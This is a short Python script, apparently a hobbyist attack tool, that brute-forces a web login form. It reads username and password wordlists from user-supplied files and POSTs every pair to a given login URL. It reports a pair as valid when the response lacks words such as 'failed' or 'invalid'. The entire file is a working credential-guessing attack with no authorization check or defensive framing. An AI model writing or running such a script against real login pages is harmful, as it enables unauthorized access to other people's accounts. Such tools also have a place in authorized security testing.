import requests
from urllib.parse import urlparse

def url_validator(url):
    try:
        res=urlparse(url)
        return all([res.scheme,res.netloc])
    except AttributeError:
        return False
def file_path_validator(file_path):
    try:
        with open(file_path,'r') as file:
            return True
    except FileNotFoundError:
        print("File not found. Please check the file path.")
        return False
    
def forceit(url,username_file,password_file):
    with open(username_file,'r') as uf:
        usernames=[line.strip() for line in uf]
    with open(password_file,'r') as pf:
        passwords=[line.strip() for line in pf]
        
        for username in usernames:
            for password in passwords:
                data={
                    'username':username,
                    'password':password
                }
                response=requests.post(url,data=data)
                if not any(x in response.text.lower() for x in ["failed", "invalid", "incorrect", "error"]):
                    print(f"[+] Valid credentials found: {username}:{password}")
                    return
                else:
                    print(f"[-] Invalid credentials: {username}:{password}")                   

def main():
    login_url=input("Enter the Login URL:").strip()
    if not url_validator(login_url):
        print("Invalid URL")
        return
    print("Enter file path for username:")
    username_file=input().strip()
    if not file_path_validator(username_file):
        print("Invalid file path")
        return 
    print("Enter file path for password:")
    password_file=input().strip()
    if not file_path_validator(password_file):
        print("Invalid file path")
        return 
    forceit(login_url,username_file,password_file)
    
    
if __name__=="__main__":
    main()

